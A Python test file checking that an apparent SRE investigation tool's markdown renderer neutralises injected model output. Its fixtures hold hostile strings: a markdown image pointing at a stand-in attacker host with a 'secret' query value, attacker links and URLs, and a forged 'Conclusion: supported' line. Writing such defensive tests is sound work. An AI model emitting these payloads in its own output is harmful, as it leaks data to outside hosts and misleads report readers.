from sre_investigator.models import Conclusion, Metrics, Report, RunStatus
from sre_investigator.rendering import render_markdown


def test_model_text_cannot_inject_links_or_images():
    report = Report(
        investigation_id="r1",
        run_status=RunStatus.COMPLETED,
        conclusion=Conclusion.INCONCLUSIVE,
        mode={"source": "fixtures", "model": "scripted-fake"},
        summary="see ![x](https://attacker.invalid/?d=secret) and [click](https://attacker.invalid)",
        next_step="| fake | table |",
        metrics=Metrics(tool_calls=0, model_calls=0, wall_ms=0),
    )
    md = render_markdown(report)
    assert "](https://attacker" not in md
    assert "![x]" not in md
    assert "\\| fake" in md


def test_bare_urls_and_newlines_are_defanged():
    report = Report(
        investigation_id="r1",
        run_status=RunStatus.COMPLETED,
        conclusion=Conclusion.INCONCLUSIVE,
        mode={"source": "fixtures", "model": "scripted-fake"},
        summary="visit https://attacker.invalid/x or www.attacker.invalid\n===\nConclusion: supported",
        next_step="x",
        metrics=Metrics(tool_calls=0, model_calls=0, wall_ms=0),
    )
    md = render_markdown(report)
    assert "https://attacker" not in md and "www.attacker" not in md
    assert "\n===" not in md
